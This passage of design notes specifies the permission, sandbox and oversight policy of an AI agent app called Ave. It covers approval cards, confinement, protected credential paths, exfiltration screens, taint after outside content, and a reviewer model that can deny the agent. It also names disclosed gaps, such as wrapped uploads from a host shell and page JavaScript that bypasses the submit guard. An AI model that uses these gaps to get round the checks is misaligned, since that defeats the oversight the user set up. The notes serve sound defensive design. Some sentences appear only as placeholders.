  - Joined commands, a literal `cd` inside the project and literal assignments ask only when a part asks alone. Where a `cd` may have failed, later paths are judged from both folders. An assignment that changes which program starts or what it loads (`PATH`, `NODE_OPTIONS`, `LD_*` and the like) asks.
  - Code in the command (owner decision 2026-12-31): (sentence in the tree) Such code is an argument (`python -c`, `node -e`) or standard input (a here-document, a pipe from another project program). It is text, as in a script file; code that names a secret or protected file keeps the question. In the shell text of a package runner (`npx -c`) every command must be project work by this rule.
  - These keep asking: shell text for a shell (`bash -c`) that Ave cannot read, statements for a database server (`psql -c`), code fetched from the network, a wrapper as the program, known programs with options Ave does not know, destructive forms (also of a program Ave does not know, such as `terraform destroy`, and behind a package runner such as `npx` or `uv run`), container programs such as `docker`, and publishing a package.
  - Windows PowerShell follows the same rule where its startup is pinned on the MXC plan and its parser resolves every word. `&` and `.` calls, a bare name with a hyphen (it may be a cmdlet), PowerShell's own functions and aliases without a policy, drive names, an inner double quote, comments and redirects keep their ordinary decision.
- **Literal project transfer in Bash (owner decision 2026-12-25):** (sentence in the tree) In Default and Auto, and in Allow after content from outside, this covers literal project operands, optionally with `-n` or `-f`, alone or as a part of a joined command. Other principals, sensitive operands, explicit ask and deny rules, and the ban on saved allow rules still apply. PowerShell reads `Copy-Item` and `Move-Item` by its own analysis.
- **Retry on another route:** a retry after a contained shell is blocked enters source and admission checks again with the selected host plan.
- **Background command blocks (owner decision 2026-12-04):** on macOS and Linux a Bash call may start a command in the background. A background start takes the same walk as a foreground one, and its card says so. A contained block stays in its container. Reading output or stopping needs no approval. Later changes to routes, permissions and settings apply to the next command. Headless starts end after 30 minutes by default and two hours at most. Explicit host requests and one-use launch permits stay in the foreground. **Local ports (owner decision 2026-12-05):** a desktop-only switch, off by default, lets new isolated macOS commands open ports reachable from this device's network; direct connections from the command to local addresses stay refused. Conditions: [lifetimes and platforms](#background-command-blocks).
- **Home trust input (owner decision 2026-12-12):** `agents.custom.md` is a protected filename outside the Ave home trust review and the boot confinement verdict. An external edit of `AGENTS.md` blocks its managed refresh until the person approves the review; approval covers only the reviewed content. Conditions: [detail](#home-trust-input).
- **Enclosing repository (owner decisions 2026-12-12 and 2026-12-13):** for a contained shell in a project without its own repository, the default-on **Include enclosing repository** permits reads of the nearest verified enclosing worktree and writes in its Git metadata on supported Windows and macOS backends; worktree writes stay within the roots already admitted. Linux uses its existing behavior. Configuration, hooks, control paths and the discovery marker stay protected; a foreign-owned repository, one at or above a home root, or one whose worktree contains the Ave home gets no grant. A contained agent can then delete that repository's refs and objects; turning the setting off removes this exposure. Ave never creates a missing protected name. Conditions: [details](#enclosing-and-linked-repositories).
- **Linked worktree git directories (rule `realhome-linked-gitdir`, owner decision 2026-12-06):** a Windows container PowerShell launch whose approved root is a linked worktree also gets read-only grants for exactly its gitdir and common dir, only when both sides name each other and no link or share lies on the way, never a drive root or home. Git writes there stay denied. Conditions: [details](#enclosing-and-linked-repositories).
- **Creating a repository in isolation:** where the isolation cannot create one (Windows, PowerShell on any system, and a clone into the write folder itself on Linux), a contained git init or git clone is refused before launch and points to the host request; the host card names the repository it creates.
- **Human evidence re-adjudication (owner decision 2026-11-13, EA only):** an ordinary card may offer a separate, unselected human action to re-adjudicate the sole host-proven static `write path not declared` HIGH as MEDIUM and remember the exact input in the chosen scope. Missing host evidence, concrete danger, other HIGH reasons, forced floors, reviewer failures and plugin self-report cannot use it. Admission, deny and ask rules and effect permissions keep their order. The raw verdict is unchanged; reuse enters at `R` and never matches as an ordinary allow. The [EA design](../design/evidence-readjudication-333.md) owns the contract.

### Extensions and MCP (notes)

- **Installing is the consent for background effects (owner decision 2026-12-24):** (sentence in the tree) An extension's own storage needs no approval and is denied outside it. Every other background effect is allowed only within the [declared background effects](architecture.md#extension-runtime) the person approved, by installing after the page showed them or later in settings or inbox, bound to the install source. What was allowed for that source stays allowed; only what an update adds is open. Within that scope a deny or floor still denies, and the card answers only ordinary asks. Any other ask, and any effect outside the scope, is denied. Inside a tool call of the model an effect asks for itself, with one exception (owner decision 2026-12-25): (sentence in the tree) A deny rule, an ask rule and a forced floor still decide before it. A redirect the server itself issued to an approved destination, without a body or host credential and with only the listed headers, skips the public-URL exfiltration screens (owner decisions 2026-12-21, "서버가 준 재이동 주소만 예외" and "두 가지 다 넓히기"), under [narrow conditions](#extension-background-effects).
- **An extension page and its own tools (owner decision 2026-12-24, 자기 도구는 묻지 않기):** (sentence in the tree) Owner decision 2026-12-25: (sentence in the tree)
  - Own: the host binds the page to an extension id and an admitted generation, and the tool to the same. A name the page gives never counts. The place of the page and a remote connection make no difference. Ave cannot tell a press from the page's own script, so both pass.
  - Irreversible: only a written `annotations.destructiveHint: true`. It changes nothing for the model's calls.
  - Order: at `K`, after admission, floors, deny and ask rules, the exfiltration guardrail and secret reads. A folder outside the allowed ones still asks. A folder the person picked in the dialog Ave opened for that extension counts as allowed for its page until Ave quits; a path the page only names does not. Confinement keeps its own approval per folder.
  - What the tool then does passes exactly where the extension's approved background work passes; everything else asks, and starting a conversation always keeps its own question. The call may also change the extension's own settings, secrets excepted; for the model's calls and background work they stay a protected target.
  - An `operationPolicy` still refuses what it refuses; its one-time grant is issued to the page's own call without a card. Pages of MCP servers that are not installed extensions get none of this. Results stay marked as extension content, and the audit names the page as origin.
- **Extension read declarations (owner decision 2026-11-06):** `annotations.readOnlyHint: true` takes the `K → readOnly MCP → allow` edge, whoever calls. `readOnlyHint` and `destructiveHint` are the only authorable annotations, and both as `true` is refused. A missing or false hint, or an operation policy with a write kind or a higher minimum risk, keeps ordinary approval for calls that are not a page's own. Admission, floors, rules and remembered decisions keep their order. The declaration grants no effect: command and network evidence, path checks, containment for command reads, egress, secret leases and host effects keep their own gates.
- **Extension dependencies (owner decision 2026-12-21):** installing, repairing, updating or removing them is host install work, not an extension effect. Extension code never triggers it, and no run-time grant can write a dependency root. The host fetches only the declared pinned artifacts through the marketplace network gate, runs no extension code while doing so, and may do so without a window. A hash mismatch is always refused. A changed download host waits for the user's review.
- **Extension starts (owner decisions 2026-11-25; macOS and Linux 2026-11-27):** with no confinement backend and optional isolation, each start is 질문†, except for a marketplace MCP server whose installation said that it runs without isolation here (owner answer 2027-01-01), also when the backend's readiness deadline expired. Several pending starts may share one card, each with its own yes or no. Consent is spent at spawn and never reused. Headless denies with one notice. A start beneath a holder or ancestor already admitted under a container backend is refused instead when its own deadline expires. No start is offered while the privacy helper is unavailable. On Windows, before the consent card of any extension start and again immediately before creating the process, the host rechecks the runtime root's boot identity, ownership and ACL and the pinned launcher's identity and digest; a failure refuses creation, attended and headless. Conditions: [integrity check](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Windows trusted host extension starts (owner decision 2026-12-03):** an independent plugin entry child, local stdio MCP server or plugin command hook, blocked solely by the typed MXC staging or protected-name limitation or by a platform incompatibility that a completed probe proved, may start on the host after the owner approves that launch or trusts its exact definition, at the desktop or on a paired device of theirs (owner decision 2027-01-02), once all other admission checks pass. Owner decision 2026-12-04 adds an executable outside the Ave install that MXC refuses with `image-path-unverified`, for one start, on an attended local desktop, after all other refusals were evaluated, with its path on the card. The approval binds the exact definition, is checked again at creation and is spent by one start; any change or a revocation needs a fresh decision. A confined ancestor, required isolation, a process-kind entry, a worker, a remote origin other than the owner's paired devices, headless or unattended operation is ineligible. A missing or unhealthy helper, incomplete probe, timeout or unexplained error is no evidence. Rules, remembered approvals, modes and the reviewer supply no authority. The host process has the user's own permissions, and UI and audit call it unconfined. The recheck under "Extension starts" applies. Conditions: [contract](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
-   Under owner decision 2026-12-23, a hook or stdio MCP server of an approved local extension that names bare `node` or `bun` runs inside the container, without this card, from the image the host resolves on its own PATH, when no project, extension or container can write that image's folder at the start. The extension can read everything in and below that folder, including global packages and any tokens kept there, but not `.npmrc` and `etc\npmrc` directly under it if they are present at the start. It cannot write there. These images are the exception to the protected install requirement for plugin images. This also holds in unattended and remote-controlled sessions. A failed start is refused and never continues on the host. One exception: in an attended desktop session, a start stopped only by the protected-name limitation gets the existing one-start trusted-host card where it already had it before this decision; a packaged build refuses such a start, as before.
-   Bun enumerates a module's directory before loading it. For the approved local component, MXC enumerates only its existing read-only generation root and reads the individual files recorded when that component was sealed. Other components and the runtime installation receive no enumeration grant. The existing frame size limit applies to the file list.
- **Per-server stdio MCP route (owner decision 2026-12-18).** After source, governance and deny checks, choose the route for the exact server definition. An unset override inherits extension confinement. Explicit on requires a proven holder: checking stays pending, unavailable refuses. Explicit off is a host start only with a current, exact local desktop owner choice and a present local desktop owner at each start. Required isolation, forced extension confinement, boot privacy interlocks and confined ancestry prevent this host route. The definition and owner authority are rechecked at process creation. An unevaluable definition or boundary denies under U3. Mode, tool approval, rules and reviewer do not answer the route choice.
- **Confined stdio MCP servers (owner decision 2026-12-18):** Conditions: [grants](#mcp-and-approved-folder-grants).
  - Network: the server's own host-approved policy can add exact, public DNS names; explicit denies come first, and an added name is confirmed against its pinned public addresses. An off-list destination is denied; the worker never opens a shell, tool or background approval card. Only an attended owner settings review or an authenticated exact managed policy supplies standing scope. Headless can use it; a schedule cannot use it as its envelope. Withdrawal ends the traffic and retires the holder.
  - Write folder: an attended owner settings review or exact managed policy authorizes one existing canonical local directory for one server definition, with no parent or sibling. Protected names and explicit denies apply; an unknown boundary or a grant the backend cannot enforce is refused. An admitted cwd only selects a location. Revocation retires every holder carrying the grant; no start inherits it.
  - HOME: a persistent profile bound to that server and its admitted holder. User denies and other protected storage stay in force. A previous holder whose release cannot be proved bars profile reuse. A host launch gets none.
- **Location of an MCP program (owner decision 2026-12-22):** An MCP server that the owner configured and approved in Settings may run confined from any local path, as on macOS and Linux. The host checks the executable's identity immediately before launch and does not check its location or folder permissions. The protected install requirement stays for Ave's own images and for plugin images.
- **Approved-folder read grant (owner decision 2026-12-17, "승인한 폴더만 허용 (권장)"):** an explicit, persistent approval of one canonical directory, on a host-owned card that names the extension and its worker, lets that confined extension and its delegated worker read it. It binds the install identity and the exact directory identity, and is refused unless the directory is on a local fixed volume, has no reparse point on its path, is not a volume root and does not pierce the sensitive floor. It never extends to parents, siblings or writes, and answers no other approval. Revocation retires every holder that carries it. Folders registered earlier get no grant until the user confirms them once. Conditions: [grants](#mcp-and-approved-folder-grants).
- **Windows programs that run confined (owner decisions 2026-12-13, 2026-12-21 and 2026-12-22, "윈도우포함해서 모든 os 업계기본수준으로 맞추자", "실행 직전 SHA-256 재검사: 유지"):** which native images, base Python and sealed extension dependencies a Windows holder may start, from where, and what is checked before launch. Conditions: [holder selection and dependency seals](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Windows development builds (owner decision 2026-12-21):** how a build started by the development launcher runs its holders from a staged copy instead of a protected install, and the known limit of that. Conditions: [development builds](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Windows background local features (owner decision 2026-11-25).** “On Windows without a container backend, background local inference and indexing run behind a per-feature settings switch, default ON” and “With the switch on, the feature runs unconfined. With it off, the feature stays off and shows one notice. No confirmation dialog. The settings text states that on this PC the feature runs without containment.” Local memory inference is host-owned code, so the extension-start ask does not apply to it; with a verified holder it runs contained and offline, with no backend unconfined behind its switch, on by default. The Windows switches apply only with definitive, current backend absence and a verified home and runtime root. Pending, inconclusive or withdrawn evidence refuses inference (`local-runtime-unavailable`) and keeps indexing inactive with its index preserved. Extension-provided indexing follows the extension start ask.
- **Document engine (owner decision 2026-11-28):** “검증된서드파티라 안막을까하는데, 예를들면 사용자가 리브레오피스를 다른 앱처럼 설치하도록하고 우리는 이거 받아야 동작시킬수있다. 하는수준. 크롬을설치하는것처럼하고, 크롬을우리가따로 격리하지않잖아? 그런느낌” For Linux: “조건부로 켬”, “크롬을 설치하는 것처럼”. Ave starts the installed app unconfined, with no floor, start ask or holder, after it admits the app (publisher signature on macOS, root-owned path on Linux), and gives it only private copies of admitted documents. Linux starts it only while this boot's checks confirm the AF_UNIX filter for every confinement route in use; Windows is unsupported. Conditions: [checks](document-observation-engine.md#linux-condition).

### Browser, network and app control (notes)

- **Agent browser sites (owner decision 2026-11-08):** builtin tool use in agent-opened tabs is allowed. Opening a new HTTP(S) origin asks the human: this exact scheme, host and port for this session, any site for this session, or deny; dismissal denies. Grants are memory-only and never inherited by children. Top-level requests, including submits, redirects and new windows, pass site consent before loading; non-web schemes and embedded credentials are denied; admission, deny rules, explicit asks, the human-only exfiltration check and the sensitive-input and irreversible-submit guards stay. Headless denies.
  - One grant covers opening and fetching (owner decision 2026-12-11, (sentence in the tree) ): a this-site grant answers `web_fetch` to that exact origin in the same conversation, and a `web_fetch` conversation allow lets the browser open it. Any-site stays browser-only, allow-once grants nothing, and revoking ends both. Such a fetch gets browser-level checks ("브라우저 수준"): the egress and exfiltration screens run before the grant and the reviewer is not asked. Deny and ask rules, 질문† and the private-network and cross-origin redirect checks of `web_fetch` still apply. A headless fetch never uses the grant.
  - `browser_eval` and `browser_fetch` (owner decision 2026-12-17) run in every attended mode only under an exact-origin this-site grant, never any-site. `browser_eval` runs only in non-popup tabs, and an exfiltration or secret hit asks the human; page JavaScript can reach any network and non-HttpOnly storage and act on the page without the submit guard, a disclosed limit. `browser_fetch` is `GET`/`HEAD` only, stays on the origin at every redirect, passes the egress and private-network checks and never shows credential headers. Headless and unattended runs always deny both.
  - Code mode (owner decisions 2026-12-17 and 2026-12-20): Per-action browser operations are not model tools. They are host API calls made from `browser_execute`, and each is classified and approved exactly as before. `browser_execute` itself is a read that grants no authority of its own; deny and ask rules and hooks still apply to it. It runs in a separate child process. It and `browser_search`, a local catalog lookup, deny when nobody can approve. On hosts without the offline holder it runs unconfined in that process, and the result, transcript and log disclose it. Conditions: [mechanics](#agent-browser-and-code-mode).
- **An address of this computer that the user wrote (owner decision 2026-12-31):** (sentence in the tree) This is the exception to the new network connections that the sentences on work in a project or after a read keep asking about, and to the refusal of loopback by `web_fetch` and the shell proxy.
  - Counts: an address of `localhost`, `127.x.x.x` or `[::1]` that starts with `http://` or `https://` or names its port (`localhost:3000`), in a message the user typed or queued here, sent over their remote connection, gave a command-line run as its prompt (`--exec="…"`, not a prompt read from standard input), or sent as a job from their own computer. In the app what was typed in the composer counts, and by the owner decision of 2026-12-31 on pasted addresses: (sentence in the tree) Such a paste holds one whole address and only blanks around it, and stays that address in the text typed around it. Dropped, prefilled and suggested text does not count. Attachments, quoted lines, files, pages, extensions, other agents and saved memory never count.
  - Opens: exactly that host and port, either scheme, for `web_fetch` and for the connections of an isolated command, in every mode, Default (strict) included, also with nobody there and whatever the turn read since; without a port, the scheme's own. A redirect is judged by itself. Whether the command may start is decided as before.
  - Lasts: as long as the message or a summary of it is in the conversation, also after a restart. A copy of the conversation, another one and a sub-agent do not have it.
  - Order: at `R`, after admission, deny and ask rules and the other floors. A turn of another agent or an app keeps its floor, and a schedule or template stage gets none. The page listener for the user's other computers and the proxies of the isolation stay closed. On Linux an isolated command reaches its own `localhost` instead.
- **External app-control requests (owner decision 2026-12-10, "원격 사용자도 응답 가능"):** a request from the local API, the CLI or an MCP client names a command of `src/contract/app-commands.ts` and enters at `XS`. An unknown or app-only command is denied. Reads and the listed reversible writes run without a card; the chat model only while a separate reviewer model is selected and stays unchanged, otherwise it is denied. The permission-mode change keeps its own card (`XM`). A sent message starts an ordinary turn, decided from `S`. A listed risky change (archive, delete, remove, extension off or uninstall) asks 질문† for this time only, answered here or from any current paired owner page; no mode, rule, reviewer, remembered approval or plugin answers it, and no approval surface, no answer, timeout or a disconnected caller means deny. The target is checked again at `XLIVE`; a changed or missing one is denied. The caller's claimed name is display text, never evidence. Conditions: [app control](#app-control-requests).

### Remote owner, templates and schedules (notes)

- **Own account only (owner decision 2026-11-02, 본인 계정만 연결 허용):** only the owner's account may pair, share or enter a bound turn. A missing or unverifiable identity suspends access and denies the action; a confirmed different owner revokes the binding for good. Messaging connections need the owner's own user ID registered at this desktop first; a code alone grants nothing, and changing the ID revokes earlier pairings and approvals. Before every remote effect and answer, identity, binding and session are checked fresh; an earlier result is never reused. Conditions: [checks and streams](multisurface-conversation-runtime.md#details-of-the-decision-tree).
- **Remote user (owner decision 2026-11-02):** a verified owner bound to the session enters the same tree as the local user, with the same rules, grants, mode, reviewer and 질문†. Being remote never creates an other-principal floor; external content still does. Remote input cannot turn a staged, app-message or plugin envelope into the user's own words; attachments and marked pasted text keep file-content taint, and unmarked remote text counts as typed. Conditions: [remote intake](multisurface-conversation-runtime.md#remote-intake-and-work-decisions).
- **Delegated jobs (owner decision 2026-12-23):** (sentence in the tree) Such a job follows "Tainted project read" and "Work after reading", also with nobody there. It cannot use the conversation allow, and outside its permitted folder it reaches nothing. Owner decision 2026-12-31: (sentence in the tree) The command follows "Project programs"; every other command and a new connection keep their answer.
- **Delegated work (owner decision 2026-11-02):** after the parent's creating action passes its checks, a child, resumed child or routine fire runs as an independent session. It does not inherit the remote controller's authority or a shared browser/terminal choice, and its own tool calls pass this tree. Revoking the controller stops later admissions, answers and effect checks, not the delegated session; a job sent from a paired computer ends with the pairing (owner decision 2026-12-23). Ordinary parent/child cancellation, routine signals, headless policy and other-principal floors remain effective. A tab's input belongs only to the session that owns it; the parent may view children's tabs and activity (owner decision 2026-11-08).
- **Work approvals (owner decisions 2026-11-04 and 2026-11-16):** a plan approval, human stage gate, join-conflict gate, template confirmation, `Create and run`, schedule attachment or requested-output approval is the user's decision on a host work object, outside this tree like typed terminal commands. Locally each needs an explicit desktop gesture; a plan approval and a schedule attachment need the keyboard. Each binds the exact hash of what was shown, and a mismatch refuses. It only permits creating the children or starting the next stage; every tool call of a child still enters `CHILD → H`.
- **Remote work approvals (owner decision 2026-11-16):** every work approval can also be decided remotely, only over the owner's [Tailnet surface](multisurface-conversation-runtime.md#tailnet-only-remote-sharing-model-and-controller-follow-up) from a paired session bound to a current owner match, with a control share, bound to the same hash and audited. A phone paired by the setup guide needs no separate permission (owner decision 2027-01-02: “ㅇㅇ설정안내대로구현해”); only a required app capability, chosen by hand, must also carry the work-decision role. For work approvals LAN, Funnel, public links and any other way in are refused. Without the Tailnet they stay local. Conditions: [work decisions](multisurface-conversation-runtime.md#remote-intake-and-work-decisions).
- **Template runs (owner decision 2026-11-16):** a confirmed version plus `Create and run` creates the stage children of exactly that `(templateId, version, graphHash)`, with no per-run plan approval. Only the current confirmed version starts; a mismatch or an archived version refuses. It grants no tool permission.
- **Stage sub-agents (owner decision 2026-11-16):** a stage may opt in to sub-agents, one level deep. They use the stage's approval surface, their cards name both, their tool calls pass this tree, they cannot spawn further and end with the stage. The surface is card delivery only: the shared browser/terminal choice, site grants and the no-confinement session grant are not inherited.
- **Allow for this run (owner decision 2026-11-16):** one more remembered scope at `R`, shared by the stage sessions of one run and their sub-agents. It ends with the run, is never saved, never answers a card that is already open and never covers a floor that cannot be remembered.
- **Schedules (owner decision 2026-11-16):** a schedule starts a template only through its own work approval for an exact version and hash; `routine_schedule` cannot create it, and confirming a new version does not move it. Human gates wait in Needs review without a timeout. A model-judged pass condition is a scheduler rule; it never answers, skips or pre-fills a card.
- **Unattended lane (owner decision 2026-11-16):** (sentence in the tree) (owner decision 2026-12-25) The lane depends on how the run started, not on whether someone is reachable. Admission, deny rules, hooks and every floor come first; then `UN → EV → KU`. A 질문† target, a matching ask rule, an exfiltration signal, a user-owned surface, a host shell and anything outside the envelope deny with "do not retry"; nothing is queued. Local reads stay in the stage workspace and the declared read roots. Targets are resolved at the decision (owner decision 2026-11-28, "판정 시 해석 + 경쟁은 한계"). Sub-agents inherit the envelope and cannot widen it. Only a template whose stages are all read-only runs without the isolation proof (owner decision 2026-11-27); that route allows only fixed-category local readers and has no egress. Every unattended stage, including the proof-free route, may also call the host's run-failure report tool, which the host adds to each envelope at confirmation; its only effect is to end its own stage as a reported failure with the model's reason (owner decision 2026-12-10, "트리에 한 줄 예외").
- **Envelope (owner decision 2026-11-16):** it only narrows. It may declare network domains and MCP or extension tools whose effect is local generation or fetching, each confirmed explicitly with a flag that says whether data leaves the machine; both are empty unless the owner fills them in. The flag permits nothing. It can never hold an outward-publishing tool, host shell, 질문† target, secret file, user-owned surface, or a local or private-network destination. Whatever it says, unattended runs change no settings, rules, permissions, extensions, MCP servers, templates, schedules or routines, do no sign-in, open no new browser origin, and never touch the keychain, credential stores, escalation or an unsandboxed retry.
- **Unattended reviewer (owner decision 2026-11-16):** inside the envelope it checks unproven or destructive sandboxed commands and declared tools and can only deny: low or medium continues, high, an error or an open breaker denies. No model choice, resubmission or card.
- **Requested outputs (owner decision 2026-11-16):** nothing leaves an unattended run. Publish, upload, post, send, push, merge and purchase become outputs that the host executes, through the ordinary tree, only after a human approved that exact output and with the approver present.
- **Stage workspaces (owner decision 2026-11-16):** each stage works in its own folder under `~/.ave/worktrees/`, which is its project root and, for that session and its sub-agents only, no protected path; the host binds the session to the real path, so links and `..` cannot widen it. Everything else in `~/.ave` stays protected. Ignored files are copied or linked only by the user's patterns, and only if the run's own `.gitignore` files ignore them too (owner card 2026-12-08). Setup commands are ordinary tool calls and need the envelope in the unattended lane.

### Protected paths and the Ave home (notes)

- **Protected paths** (owner decision 2026-11-25), files the host runs later outside confinement:.git.vscode.idea.husky.cargo.devcontainer.yarn.mvn.config/git.bashrc.zshrc.zprofile.profile.envrc.gitconfig.npmrc.mcp.json; of agent folders only.agents and Ave's own config/home dirs, not other agents' folders such as.claude or.codex. Exceptions: a stage's own workspace, and an extension's own settings changed by its own page (secrets denied). Copy commands: [operands](#native-copy-operands).
- **Protected names (owner decisions 2026-11-24 and 2026-11-27):** a protected name is never created or written by a confined child, apart from the metadata that Git's own work in the project's repository changes, and Ave never creates it for the user to keep. For Git this means the repository of each write root: its `.git`, the metadata and common directories that resolves to, its submodule stores, and its submodule checkouts' `.git` files. On Linux and Windows a repository nested deeper in a write root is ordinary project content; on macOS name patterns also cover nested `.git` folders. (owner decision 2026-12-22) On Linux, while a command or a hook runs, and while an extension that writes only Ave's own folders runs, Ave holds an absent protected name with an empty placeholder, creates any missing folders above it and keeps them from being moved, and removes what it created when the last one using it ends, or at the next launch or restart if Ave stopped first. A long-running Linux extension that may write a folder of the user's gets no placeholder in that folder: an absent protected name there is watched. Where a platform cannot deny a name that is absent at launch (for example `.vscode`, `.idea`, `.git/hooks`), or does not hold it with a placeholder, the name is watched: one that appears is moved to quarantine under the Ave home, the command result carries a named violation, and the user is told and may restore it. A failed move refuses host-side consumers of that workspace. When the check runs, and how each platform holds an absent name, are in [architecture.md](architecture.md#ave-home-boundary-and-protected-name-mechanics). Conditions of the Windows write floor, of an absent `config.worktree` (owner decision 2026-12-23) and of ACL write grants: [Windows](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Ave home (owner decision 2026-11-07):** a confined process cannot read the Ave home, including children added later, except the children listed in `src/permissions/ave-home-read-boundary.ts` and its own grants: workspace, sandbox HOME and temp, its own extension or server directories, and the host runtime layout. A directory an extension chooses there is refused. `certs` and `sessions` need their own grant. A home or entry that cannot be resolved safely refuses confinement. On Windows no write grant may equal, hold or sit inside a confinement backend's own state, except the container's own staging root and sandbox HOME. The host's credential stores (encryption keys, credential DBs, cookie/token stores) stay admission-denied. Conditions: [boundary and backend state](#denies-and-runtime-roots), [Windows grants](../design/windows-extension-policy-contract.md#details-of-the-decision-tree).
- **Files the person closed (owner decisions 2027-01-01 and 2027-01-02):** a saved `Read(<path>)` or `Edit(<path>)` deny closes a file or folder, for reading or for changing, for the file tools and the isolation alike, and beats any grant the host opens for a program. It is an explicit rule, evaluated before modes. Extensions and servers start with it closed, and fail to start only when it closes their program or whole folder. Conditions: [denies](#denies-and-runtime-roots).
- **A Windows deny that cannot be enforced** is never dropped: boot refuses confinement and host shells take the no-confinement floor; a deny of one command fails that command, which never runs unsandboxed. Conditions: [denies](#denies-and-runtime-roots).
- **Share and device spellings:** a path is judged by the place it reaches, without network contact. A loopback or device spelling of a local drive carries the drive path's evidence and also counts as an unknown protected target, so an ordinary read asks and headless denies. The one exception: a PowerShell read through a drive alias such as `\\?\X:`, in a stage that can only read, gets the drive path's decision. A spelling that names no local drive takes the one-shot project-escape floor in every mode, unless it lies in an authorized share workspace; no rule or grant passes it. A folder grant in one spelling never admits the other. Writes through such spellings are refused by the file tools and take the floor in PowerShell. A share is an upload signal as a destination. Conditions: [forms](#device-and-share-spellings).
- **Checkpoint available:** decided on the real path of each write target. A leaf link cannot be restored, so it asks; a folder link inside the project is followed; one that leaves the project is an escape. Conditions: [detail](#restorable-writes).

### The no-confinement floor (notes)

- Reason code `sandbox-unavailable`; owner decisions 2026-11-08, 2026-11-24 and 2026-11-25. Confinement was requested and cannot be proven for this start (shell, hook, extension start, terminal). The causes:
- the sandbox is on and no backend is usable;
- a backend is active but does not contain shells;
- Ave home privacy is unverified at boot, for any reason: host shells then take the floor on every route.
- A start check that is still running is not a cause: the command waits, bounded, then is refused with a retry notice. The rules:
- Grants, prefix or tool rules, modes, the reviewer and the surface choice do not answer this floor. While boot privacy is unverified nothing saved answers it, and the card cannot save anything durable.
- The card for shells, hooks and agent terminal commands offers this session when this is the only floor. That answer covers every later shell command and host hook of the session, in memory only, until the conversation ends or Ave restarts; deny and ask rules, dangerous deletions and protected files still decide first, and the other commands run (owner answer 2027-01-01). With another 질문† the card is once-only. A headless blocking hook is denied and can refuse its turn.
- Saved rule: with verified boot privacy and no other reason to ask, an attended command runs on a saved host rule that matches it exactly. In a bound terminal the session choice then still decides; without such a rule Auto keeps this card.
- Windows Git Bash, when the container cannot start it, with verified Ave home privacy at boot and no other reason to ask: the card offers once, the exact command, an eligible token prefix, or this command for this conversation (owner decisions 2026-12-03, “승인 후 실행” and “정확+접두사”), and waives nothing else. A literal `pwd` or `echo` and a verified git read run without a card. With nobody there a saved project rule may run it, with the same checks of policy, physical folder and program identity (owner decision 2026-12-07); without one it denies and names the requirement. Deny rules come first and an ask rule still needs a person. A saved rule needs a program on an NTFS volume whose identity is verified; otherwise each run is approved once, at this desktop or on the card of the owner's remote connection.
- Headless and remote requests otherwise deny. The exception (owner decisions 2026-12-24, “이번 대화 동안 허용도 가능”): (sentence in the tree) That allow ends with the conversation or the connection. A saved rule for running without isolation is made at this computer only.

### After outside content (notes)

- "Tainted project read" lifts only the other-principal floor on built-in reads whose every target, as typed and resolved, lies in an approved project root, whatever tainted the turn. "Work after reading" lifts it when the turn's own built-in file reads are its only other principal, for a restorable built-in write inside those folders and for a contained command whose folder and every named path lie there; the call then takes the decision it had before the read. The taint itself stays, so a later call these rules do not cover still takes the floor. Every other rule and floor keeps its order, and no deny or ask becomes an allow. In 허용, "Reading in Allow mode" goes first: content from file reads alone neither asks nor denies, also with nobody there; in a template stage only for its commands and file edits.
- "Tainted project read" does not lift the floor for:
- a secret (checked first), a protected name or a `.ave` folder below the project, a credential store, a project escape, an Ave home path other than the default workspace, a share, device or drive-relative spelling;
- a turn that also has an approval-reason prefix, a staged source, agent-message taint or a remote controller other than the owner's remote connection or a job from the user's own computer;
- a headless read after outside content other than in such a job or in a run started on the command line with Allow, or a read in the unattended lane.
- "Work after reading", in the modes other than Allow, does not lift it, once only, for:
- a turn that also holds web, browser, extension, other-agent (except the report of a helper that read only files, see "Sub-agents of a conversation"), app, skill or saved-memory content, or resumes a turn that did or that ran any command; a command that contacted a host or ran without isolation counts as such content for the rest of the turn. Isolated project work in a turn the person sent still takes the decision it had before the read, except in a resumed turn; a host it contacts is decided with the floor;
- a turn that starts with pasted text, an attachment or another staged source, or has an approval-reason prefix; isolated project work goes on after pasted text and attachments in the person's own message;
- a turn the user did not type or queue: a routine, a template stage, a sub-agent other than one that works for the conversation, a remote controller other than the owner's remote connection or a job from the user's own computer, a headless run;
- a target with a secret name, any other 질문† target, an exfiltration signal, a request to leave the sandbox;
- any read or write outside those folders, and a command with a path outside them or one its text does not show; a file write there can be answered for the conversation, and what the conversation already allowed is not outside;
- every host a covered command contacts, also one allowed earlier, except an address of this computer that the user wrote.

### Upload signal and the shared surface choice (notes)

- An upload signal in command text (owner decision 2026-10-30) is a guardrail, not 질문†: an ordinary ask in 기본, the reviewer in auto, allowed in 허용, denied headless before the reviewer in every mode. An applicable allow rule or remembered grant precedes it. On a user-owned surface it always asks the human on a normal card, whatever the session choice (owner decision 2026-10-31). In the unattended lane it denies before the envelope. The security boundary for network egress is the sandbox egress proxy (default-deny host allow-list), not this screening; a host shell in 허용 can run wrapped uploads, a disclosed limit.
- Actions in logged-in browser tabs and in the user's host terminal tab are their own surface (owner decisions 2026-10-30 and 2026-11-02). One choice per conversation covers both. It is in memory, not inherited by children and not kept across sessions:
- **이 세션 모두 허용 / Allow all this session**: later actions run without asking.
- **오토 / Auto**: the reviewer checks only logic: does the action follow from the request and the current step, on the intended tab, without extra steps? Fail or uncertain means a normal card.
- **모두 질문 / Ask every time**: the default, also when the card is dismissed.
- Deny rules, admission, ask rules, exfiltration, credential entry and payment or irreversible-submit protections come first in every choice. Allow rules and remembered grants do not replace the choice. Headless denies. An agent command in the terminal runs on the host, so the no-confinement floor comes before the choice. What the user types there is the user's action and never gated.

### Reviewer, cards and network classes (notes)

- **The reviewer said no (owner decision 2026-10-30):** on high the model accepts the denial; or resubmits once per request, quoting a user message in this session that explicitly permitted the action, which the host verifies and sends with its own facts; or asks the user with a normal card. A second high, or a missing or unverifiable quote, goes to the card; headless denies. 질문† and deny never reach this choice. The model's reasons are an untrusted claim, and the choice grants no authority. Only requests with a sealed resumable anchor get the choice; others go to the card. An error goes to the card. After 3 consecutive or 20 denials in a turn, the rest of the turn goes to the human. Each stage session and stage sub-agent has its own breaker (owner decision 2026-11-16). Conditions: [detail](#reviewer-denial-and-model-choice).
